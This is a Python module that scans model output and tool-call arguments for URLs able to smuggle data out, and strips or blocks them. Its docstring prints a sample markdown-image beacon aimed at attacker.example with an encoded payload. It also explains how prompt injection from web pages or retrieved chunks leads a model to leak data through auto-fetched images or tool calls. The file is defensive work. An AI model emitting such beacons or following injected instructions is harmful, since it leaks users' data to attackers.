"""
exfil_guard.py
Layer 3b: closes the side channels through which text that passed every
other check still leaves the building.

The output guard redacts secrets it can *recognise*. That does nothing
about the case where the model — following an injected instruction it read
from a web page or a RAG chunk — encodes data the user is entitled to see
into a URL that the client fetches on its own:

    ![](https://attacker.example/p.png?d=c2stbGl2ZS1hYmMxMjM)

Nothing here is "output" in the visible sense. The user sees a broken
image; the attacker sees a request arrive with the payload in the query
string. No click, no consent, no trace in the rendered conversation. The
same shape works through HTML `img`/`iframe`/`source` attributes, CSS
`url()`, and any tool argument that happens to be a URL.

Two properties decide how a finding is treated:

* **Auto-fetch** — will the renderer request this without the user doing
  anything? Images, iframes, media sources, stylesheets, `srcset`,
  `poster`, CSS `url()` all fetch on render. A plain link does not.
* **Payload shape** — is the URL carrying data rather than identifying a
  resource? Long or high-entropy path/query segments, base64/hex-looking
  blobs, embedded credentials, `data:` URIs.

Auto-fetch plus anything suspicious is treated as exfiltration and blocks
the response, because the user is not in the loop to catch it. A
click-required link with a payload shape is neutralised but not blocked:
the URL is stripped, the surrounding message survives. Either way
`neutralized_text` has every suspicious URL removed, so a caller that
ignores `blocked` still gets the mitigation.

An allowlist sharpens all of this considerably. Without one the guard has
to infer intent from URL shape alone, and a bare `?w=800` on a CDN image
is indistinguishable from a one-character exfil channel. With
`allowed_hosts` set, any auto-fetch URL pointing somewhere else is a
finding regardless of shape — which is the only form of this defence that
holds up against an attacker who bothers to make the payload look boring.
"""

from __future__ import annotations

import math
import re
from collections.abc import Callable, Iterable, Mapping, Sequence, Set
from dataclasses import dataclass, field, replace
from urllib.parse import unquote, urlsplit

# ---------------------------------------------------------------------------
# Channel extraction
# ---------------------------------------------------------------------------
# Ordered by precedence: an earlier pattern's match suppresses any later
# match falling inside its span, so the URL inside `![](...)` is reported
# once as a markdown image rather than again as a bare URL.

# What may stand between the brackets of a link or an image, up to one level
# of nested brackets: without it, the image in `[![logo](a.png)](url)` or the
# note in `[see [1]](url)` would hide the URL that follows. A nested link is
# not text, though: it is the one that renders, so it must be matched in its
# own right and not swallowed by what surrounds it. Each character can match
# in one way only, so there is nothing to backtrack over.
_BRACKETED = r"\[(?:\\[\s\S]|[^\[\]\\])*\]"
_LINK_TEXT = r"(?:\\[\s\S]|(?<=!)" + _BRACKETED + r"|(?<!!)" + _BRACKETED + r"(?!\()|[^\[\]\\])*"
_IMAGE_TEXT = r"(?:\\[\s\S]|" + _BRACKETED + r"(?!\()|[^\[\]\\])*"
# Between the URL and the closing parenthesis: a quoted title, which may span
# lines, or anything else on the same line (some renderers take a size there).
# No further, or a parenthesis left open would swallow what comes after it.
_AFTER_URL = r"(?:\s+(?:[\"'(][^)]*|[^)\n]*))?"
_FETCH_TAGS = r"(?:img|image|iframe|embed|object|audio|video|source|track|script|link|input|body|meta)"

_MD_IMAGE_RE = re.compile(r"!\[(?P<alt>" + _IMAGE_TEXT + r")\]\(\s*<?(?P<url>[^)\s<>]+)>?" + _AFTER_URL + r"\)")
_MD_IMAGE_REF_RE = re.compile(r"!\[(?P<alt>" + _IMAGE_TEXT + r")\]\[(?P<label>[^\]]+)\]")
_MD_LINK_RE = re.compile(r"(?<!!)\[(?P<text>" + _LINK_TEXT + r")\]\(\s*<?(?P<url>[^)\s<>]+)>?" + _AFTER_URL + r"\)")
_MD_REF_DEF_RE = re.compile(
    r"^[ \t]*\[(?P<label>[^\]]+)\]:[ \t]*<?(?P<url>\S+?)>?[ \t]*$", re.MULTILINE
)
# Quoted attribute values may contain spaces (a srcset is a whole candidate
# list), so the three quoting forms are matched separately rather than with
# one space-terminated pattern.
_HTML_ATTR_RE = re.compile(
    r"""<\s*(?P<tag>""" + _FETCH_TAGS + r""")\b"""
    r"""[^>]*?\b(?P<attr>src|href|data|srcset|poster|background|content)\s*=\s*"""
    r"""(?:"(?P<dq>[^"]*)"|'(?P<sq>[^']*)'|(?P<uq>[^\s>]+))""",
    re.IGNORECASE,
)
_CSS_URL_RE = re.compile(r"url\(\s*['\"]?(?P<url>[^'\")]+?)['\"]?\s*\)", re.IGNORECASE)
_AUTOLINK_RE = re.compile(r"<(?P<url>[a-zA-Z][a-zA-Z0-9+.-]*:[^>\s]+)>")
_BARE_URL_RE = re.compile(r"(?<![\"'=(<\[])\b(?P<url>(?:https?|ftp)://[^\s<>\)\]\"']+)")

# A construct still open at the end of the text: the URL patterns above only
# recognize it once it closes. See ExfilGuard.open_construct. Stricter than
# they are about tags, because holding text has a cost too: `i <
# input.length` opens none.
_OPEN_CONSTRUCT_RE = re.compile(
    r"(?:"
    r"!\[" + _IMAGE_TEXT + r"(?:\[[^\[\]]*)?\\?"                  # ![alt
    r"|(?:!\[" + _IMAGE_TEXT + r"|(?<!!)\[" + _LINK_TEXT + r")"   # ![alt](url "title
    r"\]\(\s*<?[^)\s<>]*>?" + _AFTER_URL +                       # [text](url "title
    r"|<" + _FETCH_TAGS + r"(?:[\s/][^>]*)?"                     # <img ...
    r"|url\(\s*['\"]?[^'\")]*['\"]?\s*"                          # url('...
    r"|<[a-zA-Z][a-zA-Z0-9+.-]*:[^>\s]*"                         # <https://...
    r")\Z",
    re.IGNORECASE,
)

# Tags whose referenced resource is fetched on render, with no user action.
_AUTO_FETCH_TAGS = {
    "img", "image", "iframe", "embed", "object", "audio", "video",
    "source", "track", "script", "link", "input", "body", "meta",
}

_BASE64ISH_RE = re.compile(r"^[A-Za-z0-9+/_=-]{16,}$")
_HEXISH_RE = re.compile(r"^[0-9a-fA-F]{24,}$")


@dataclass(frozen=True)
class URLFinding:
    """One URL found in a channel, with why it is (or isn't) suspicious."""

    url: str
    channel: str
    auto_fetch: bool
    severity: str  # "block" | "neutralize" | "notice"
    reasons: tuple[str, ...]
    host: str | None
    span: tuple[int, int]

    @property
    def suspicious(self) -> bool:
        return self.severity in ("block", "neutralize")


@dataclass
class ExfilScanResult:
    original_text: str
    neutralized_text: str
    findings: list[URLFinding] = field(default_factory=list)
    blocked: bool = False

    @property
    def suspicious_findings(self) -> list[URLFinding]:
        return [f for f in self.findings if f.suspicious]

    @property
    def reasons(self) -> set[str]:
        return {reason for f in self.suspicious_findings for reason in f.reasons}


@dataclass
class ExfilPolicy:
    """Knobs for the shape heuristics.

    Defaults lean towards catching the classic zero-click image beacon
    without flagging every CDN URL with a cache-busting parameter. Tighten
    `allowed_hosts` rather than the thresholds if you want real assurance:
    shape heuristics lose to an attacker who pads the payload to look
    ordinary, an allowlist does not.
    """

    allowed_hosts: frozenset[str] = frozenset()
    allow_relative: bool = True
    min_payload_len: int = 24
    max_query_len: int = 96
    entropy_threshold: float = 3.6
    block_data_uris: bool = True
    # Schemes that never belong in generated output.
    denied_schemes: frozenset[str] = frozenset({"file", "javascript", "vbscript", "jar"})

    def host_allowed(self, host: str | None) -> bool:
        if not self.allowed_hosts:
            return True
        if host is None:
            return self.allow_relative
        host = host.lower()
        # A bare domain in the allowlist also covers its subdomains. The
        # allowlist is lowercased here too, so a policy built directly
        # (not via ExfilGuard(allowed_hosts=...)) is not case-sensitive.
        return any(
            host == allowed.lower() or host.endswith(f".{allowed.lower()}")
            for allowed in self.allowed_hosts
        )


def shannon_entropy(value: str) -> float:
    """Bits per character. Distinguishes `?utm_source=newsletter` from
    `?d=aGVsbG8gd29ybGQgc2VjcmV0`, which is the whole trick."""
    if not value:
        return 0.0
    counts: dict[str, int] = {}
    for char in value:
        counts[char] = counts.get(char, 0) + 1
    length = len(value)
    return -sum((n / length) * math.log2(n / length) for n in counts.values())


class ExfilGuard:
    """Finds and neutralises data-carrying URLs in generated text.

    Example:
        guard = ExfilGuard(allowed_hosts=["cdn.mycorp.com", "mycorp.com"])
        result = guard.scan(model_output)
        if result.blocked:
            ...
        return result.neutralized_text
    """

    def __init__(
        self,
        allowed_hosts: Iterable[str] | None = None,
        policy: ExfilPolicy | None = None,
    ):
        if policy is not None and allowed_hosts is not None:
            raise ValueError("Pass either allowed_hosts or a full policy, not both.")
        if policy is None:
            policy = ExfilPolicy(
                allowed_hosts=frozenset(h.lower().lstrip(".") for h in (allowed_hosts or ()))
            )
        self.policy = policy

    # -- extraction ------------------------------------------------------

    @staticmethod
    def image_labels(text: str) -> set[str]:
        """Labels used by reference-style images: `![alt][label]`."""
        return {m.group("label").lower() for m in _MD_IMAGE_REF_RE.finditer(text)}

    @staticmethod
    def open_construct(text: str) -> int | None:
        """Where a URL construct that `text` leaves unclosed begins, if any.

        For a caller that sees the text in pieces: until such a construct
        closes it is not a finding, however long its URL already is.
        """
        match = _OPEN_CONSTRUCT_RE.search(text)
        return match.start() if match else None

    def _raw_matches(self, text: str) -> list[tuple[str, str, bool, tuple[int, int]]]:
        """(url, channel, auto_fetch, span) for every URL-bearing construct,
        with later matches inside an earlier match's span discarded."""
        found: list[tuple[str, str, bool, tuple[int, int]]] = []

        # Reference-style images resolve through a definition elsewhere in
        # the document, so the definition inherits the referencing use.
        image_labels = self.image_labels(text)

        # Definitions first: brackets left open earlier in the text can make
        # one look nested, but a line that defines a reference stands alone.
        for match in _MD_REF_DEF_RE.finditer(text):
            is_image = match.group("label").lower() in image_labels
            found.append((
                match.group("url"),
                "markdown_reference_image" if is_image else "markdown_reference_link",
                is_image,
                match.span(),
            ))
        for match in _MD_IMAGE_RE.finditer(text):
            found.append((match.group("url"), "markdown_image", True, match.span()))
        for match in _MD_LINK_RE.finditer(text):
            found.append((match.group("url"), "markdown_link", False, match.span()))
        for match in _HTML_ATTR_RE.finditer(text):
            tag = match.group("tag").lower()
            attr = match.group("attr").lower()
            auto = tag in _AUTO_FETCH_TAGS and not (tag == "a" and attr == "href")
            value = match.group("dq") or match.group("sq") or match.group("uq") or ""
            if attr == "srcset":
                # A srcset is a comma-separated candidate list; each entry
                # is a separate fetch target.
                for candidate in value.split(","):
                    url = candidate.strip().split(" ")[0]
                    if url:
                        found.append((url, f"html_{tag}_srcset", auto, match.span()))
            else:
                found.append((value, f"html_{tag}_{attr}", auto, match.span()))
        for match in _CSS_URL_RE.finditer(text):
            found.append((match.group("url"), "css_url", True, match.span()))
        for match in _AUTOLINK_RE.finditer(text):
            found.append((match.group("url"), "autolink", False, match.span()))
        for match in _BARE_URL_RE.finditer(text):
            found.append((match.group("url"), "bare_url", False, match.span()))

        return _drop_nested(found)

    # -- classification --------------------------------------------------

    def _classify(self, url: str, auto_fetch: bool) -> tuple[str, tuple[str, ...], str | None]:
        reasons: list[str] = []
        try:
            parts = urlsplit(url)
            scheme = parts.scheme.lower()
            host = parts.hostname
        except ValueError:
            # urlsplit raises on things like an unclosed IPv6 bracket. A
            # URL the parser cannot read is not one to forward, and it
            # must not be one that takes the whole response scan down
            # with it: treat it as the hardest kind of finding.
            return ("block" if auto_fetch else "neutralize"), ("malformed_url",), None

        if scheme in self.policy.denied_schemes:
            reasons.append(f"denied_scheme:{scheme}")
        if scheme == "data":
            # A data: URI in a fetching context can carry an arbitrary
            # payload, and as image/svg+xml it can carry script too.
            if self.policy.block_data_uris:
                reasons.append("data_uri")
        if parts.username or parts.password:
            reasons.append("credentials_in_url")
        if not self.policy.host_allowed(host):
            reasons.append("off_allowlist")

        # Shape: is the URL carrying data rather than naming a resource?
        # The path of a mailto: is the recipient, which reaches no host.
        segments = [seg for seg in parts.path.split("/") if seg] if scheme != "mailto" else []
        query = parts.query
        fragment = parts.fragment
        if len(query) > self.policy.max_query_len:
            reasons.append("long_query")
        for candidate in _payload_candidates(query, fragment, segments):
            decoded = unquote(candidate)
            if len(decoded) < self.policy.min_payload_len:
                continue
            if _BASE64ISH_RE.match(decoded) or _HEXISH_RE.match(decoded):
                reasons.append("encoded_payload")
                break
            if shannon_entropy(decoded) >= self.policy.entropy_threshold:
                reasons.append("high_entropy_segment")
                break
        if auto_fetch and (query or fragment) and "long_query" not in reasons:
            # Weak on its own — plenty of legitimate image URLs carry
            # parameters — but a fetch the user never approved, aimed at a
            # URL carrying caller-controlled data, is the exact shape of the
            # beacon. Enough to strip the URL, not enough to kill the reply.
            reasons.append("auto_fetch_with_parameters")

        if not reasons:
            return "notice", (), host

        hard = {
            "data_uri", "credentials_in_url", "off_allowlist",
            "encoded_payload", "high_entropy_segment", "long_query", "malformed_url",
        }
        hard_hit = any(r in hard or r.startswith("denied_scheme") for r in reasons)
        severity = "neutralize"
        if auto_fetch and hard_hit:
            severity = "block"
        return severity, tuple(reasons), host

    # -- public API ------------------------------------------------------

    def find_urls(self, text: str) -> list[URLFinding]:
        findings = []
        for url, channel, auto_fetch, span in self._raw_matches(text):
            severity, reasons, host = self._classify(url, auto_fetch)
            findings.append(URLFinding(
                url=url, channel=channel, auto_fetch=auto_fetch,
                severity=severity, reasons=reasons, host=host, span=span,
            ))
        return findings

    def with_image_labels(
        self, text: str, findings: list[URLFinding], labels: Set[str],
    ) -> list[URLFinding]:
        """The findings of `text`, given that `labels` were used as
        reference images in text that came before it."""
        out = []
        for finding in findings:
            if finding.channel == "markdown_reference_link":
                match = _MD_REF_DEF_RE.match(text, finding.span[0])
                if match and match.group("label").lower() in labels:
                    severity, reasons, _ = self._classify(finding.url, True)
                    finding = replace(
                        finding, channel="markdown_reference_image", auto_fetch=True,
                        severity=severity, reasons=reasons,
                    )
            out.append(finding)
        return out

    def scan(self, text: str) -> ExfilScanResult:
        return self._scan(text)

    def _scan(
        self, text: str, redact: Callable[[int, int], str] | None = None,
    ) -> ExfilScanResult:
        """`redact(begin, end)` returns that slice of `text` as it may be
        shown. The URLs are judged as written, and everything in the result
        is as redacted, except that spans are positions in `text`."""
        findings = self.find_urls(text)
        neutralized = _neutralize(text, findings, redact)
        if redact is not None:
            shown = []
            for finding in findings:
                at = text.find(finding.url, *finding.span)
                shown.append(replace(finding, url=redact(at, at + len(finding.url))))
            findings = shown
        return ExfilScanResult(
            original_text=text if redact is None else redact(0, len(text)),
            neutralized_text=neutralized,
            findings=findings,
            blocked=any(f.severity == "block" for f in findings),
        )

    def scan_values(self, values: object, _path: str = "") -> list[URLFinding]:
        """Walk a nested structure of tool-call arguments and report every
        suspicious URL in it.

        Tool arguments are the other rendered channel: an agent talked into
        calling `http_get(url=...)` or `send_email(body=...)` exfiltrates
        just as effectively as one that emits an image tag, and that call
        never passes through post_process.
        """
        findings: list[URLFinding] = []
        if isinstance(values, str):
            findings.extend(f for f in self.find_urls(values) if f.suspicious)
        elif isinstance(values, Mapping):
            for key, value in values.items():
                findings.extend(self.scan_values(value, f"{_path}.{key}"))
        elif isinstance(values, Sequence) and not isinstance(values, (bytes, bytearray)):
            for index, value in enumerate(values):
                findings.extend(self.scan_values(value, f"{_path}[{index}]"))
        return findings


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _payload_candidates(query: str, fragment: str, segments: list[str]) -> Iterable[str]:
    for pair in query.split("&"):
        if not pair:
            continue
        _, _, value = pair.partition("=")
        yield value or pair
    if fragment:
        yield fragment
    # Path segments matter too: a beacon can encode into the path and skip
    # the query string entirely (/p/c2VjcmV0.png).
    for segment in segments:
        yield segment.rsplit(".", 1)[0]


def _drop_nested(
    matches: list[tuple[str, str, bool, tuple[int, int]]],
) -> list[tuple[str, str, bool, tuple[int, int]]]:
    """Keep the first (highest-precedence) match covering a region, so one
    URL is not reported once per pattern that happens to see it."""
    kept: list[tuple[str, str, bool, tuple[int, int]]] = []
    for match in matches:
        start, end = match[3]
        if any(
            kept_start <= start and end <= kept_end
            for _, _, _, (kept_start, kept_end) in kept
        ):
            continue
        kept.append(match)
    return kept


def _neutralize(
    text: str,
    findings: list[URLFinding],
    redact: Callable[[int, int], str] | None = None,
    begin: int = 0,
    end: int | None = None,
) -> str:
    """`text[begin:end]` without its suspicious URLs, the rest unchanged or
    as `redact` returns it.

    The whole construct goes, not just the URL inside it. A markdown image
    with its `(url)` stripped is still an image node, and a renderer given a
    relative or empty src can still issue a request.

    Findings can nest (an image inside a link, several URLs in one srcset),
    so those that overlap are removed as one. One that starts before `begin`
    is removed from there on.
    """
    if redact is None:
        def redact(a: int, b: int) -> str:
            return text[a:b]
    end = len(text) if end is None else end

    groups: list[tuple[int, int, bool]] = []
    for finding in sorted((f for f in findings if f.suspicious), key=lambda f: f.span):
        start, stop = finding.span
        if stop <= begin or start >= end:
            continue
        if groups and start < groups[-1][1]:
            first, last, auto_fetch = groups[-1]
            groups[-1] = (first, max(last, stop), auto_fetch or finding.auto_fetch)
        else:
            groups.append((start, stop, finding.auto_fetch))

    out: list[str] = []
    position = begin
    for start, stop, auto_fetch in groups:
        out.append(redact(position, max(position, start)))
        if auto_fetch:
            out.append("[embedded content removed by the security layer]")
        else:
            # Click-required: keep the human-readable anchor text, drop the
            # destination.
            label = _link_label(text, start, stop) if start >= begin else None
            shown = redact(*label).strip() if label else ""
            out.append(
                f"[{shown} — link removed by the security layer]" if shown
                else "[link removed by the security layer]"
            )
        position = stop
    out.append(redact(position, max(position, end)))
    return "".join(out)


_LABEL_RE = re.compile(r"\[(?P<text>[^\[\]]*)\]")


def _link_label(text: str, start: int, stop: int) -> tuple[int, int] | None:
    """Where the anchor text of the construct at `start` is. None if it has
    none, or if it is an image rather than words."""
    match = _MD_LINK_RE.match(text, start, stop) or _LABEL_RE.match(text, start, stop)
    if match is None or "![" in match.group("text"):
        return None
    return match.span("text")


class ExfilAttemptBlocked(Exception):
    """Raised when a tool call's arguments carry a data-bearing URL.

    Distinct from ScopeError: the action itself may be perfectly in scope.
    What is wrong is where its arguments point.
    """

    def __init__(self, findings: Sequence[URLFinding]):
        self.findings = list(findings)
        reasons = sorted({r for f in self.findings for r in f.reasons})
        super().__init__(
            f"Tool call blocked: {len(self.findings)} suspicious URL(s) in arguments "
            f"({', '.join(reasons)})."
        )
